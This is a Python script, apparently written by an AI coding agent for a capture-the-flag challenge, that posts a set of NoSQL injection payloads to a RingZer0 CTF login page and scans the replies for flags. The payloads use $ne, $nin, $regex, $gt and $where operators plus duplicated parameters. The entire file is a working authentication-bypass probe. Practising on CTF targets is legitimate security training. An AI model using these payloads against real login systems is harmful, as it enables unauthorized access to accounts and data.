#!/usr/bin/env python3
import re
from pathlib import Path
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10308/"
OUT = Path(__file__).resolve().parent / "nosql_param_probe"
OUT.mkdir(exist_ok=True)

CASES = {
    "ne_ne": b"username%5B%24ne%5D=admin&password%5B%24ne%5D=x",
    "ne_blank": b"username%5B%24ne%5D=&password%5B%24ne%5D=",
    "nin_admin": b"username%5B%24nin%5D%5B%5D=admin&password%5B%24ne%5D=x",
    "regex_not_admin": b"username%5B%24regex%5D=^(?!admin$).*&password%5B%24ne%5D=x",
    "regex_user": b"username%5B%24regex%5D=.&password%5B%24regex%5D=.",
    "gt_empty": b"username%5B%24gt%5D=&password%5B%24gt%5D=",
    "where_false": b"username%5B%24where%5D=function(){return false}&password=x",
    "dup_user": b"username=admin&username%5B%24ne%5D=admin&password=x",
    "nested_admin_ne": b"username=notadmin&password%5B%24ne%5D=x",
}


def textify(html):
    html = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    return re.sub(r"\s+", " ", re.sub(r"(?s)<[^>]+>", " ", html)).strip()


def post(raw):
    req = Request(
        BASE,
        data=raw,
        headers={
            "User-Agent": "codex-ctf-nosql-probe/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with urlopen(req, timeout=15) as resp:
        body = resp.read().decode("utf-8", errors="replace")
        return resp.status, body


def main():
    for name, raw in CASES.items():
        try:
            status, body = post(raw)
        except Exception as exc:
            print(f"=== {name} === ERROR {exc}")
            continue
        (OUT / f"{name}.html").write_text(body, encoding="utf-8")
        text = textify(body)
        print(f"=== {name} === status={status} len={len(body)}")
        print(text[:1200])
        for flag in re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body):
            print(f"FLAG-HIT {flag}")


if __name__ == "__main__":
    main()
